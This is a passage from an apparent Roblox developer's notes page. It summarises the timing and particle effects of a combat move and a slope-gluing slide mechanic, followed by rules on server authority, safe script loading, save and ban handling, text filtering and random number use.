2. **Wind move timing and layered burst (Wind Breathing).** Windup 0.17–0.3 s, a one-frame `GetPartsInPart` hitbox, knockback for 0.15–0.2 s, the effect welded and then anchored. Every emitter disabled, fired once by `EmitCount`/`EmitDelay`. Rings 2.5→18 VelocityPerpendicular; Grid8x8 wisps 0→10; four spinning arcs at 0.1 s stagger; a 0.155 s flash at size 10→0; a green-plus-white pair for each layer.
3. **Slope-glued slide (Sliding System).** 25 studs in 0.4 s (62.5 studs/s), direction locked at start, a 5-stud ground ray, project onto the slope when `normal.Y < 0.99`, add Y force only on slopes. First-person camera dips −3 at lerp 0.2. Cooldown 1 s. Use a LinearVelocity instead of the BodyVelocity, as in the other breakdown.

**Rules these files teach:**
1. The server decides damage, zone, distance and multipliers. The client may send input and aim only. See [[Combat Remote Rate Limits, Burst Control, and Shot Idempotency]].
2. A shared secret handed out by a remote is not security.
3. Never `require` by asset ID, and never let anything download and reparent a Script (`AutoUpdate`).
4. Every health change goes through server rules. A "ChangeHealth(hum, n)" remote is never OK.
5. Check save field names against load field names (the TA ban bug), and store bans by UserId, not Player objects (the ACS bug). See [[Roblox Ban API and Moderation Lifecycle]].
6. Filter every player-typed name ([[Filter User-Generated Text]]). Confirm every receipt. Save before you teleport.
7. Per-frame movement uses `dt` (the wave and the parkour wall run).
8. `math.random(a, b)` with decimals returns whole numbers. Use `Random.new():NextNumber(a, b)`.

**Back:** [[Game Systems Index]]
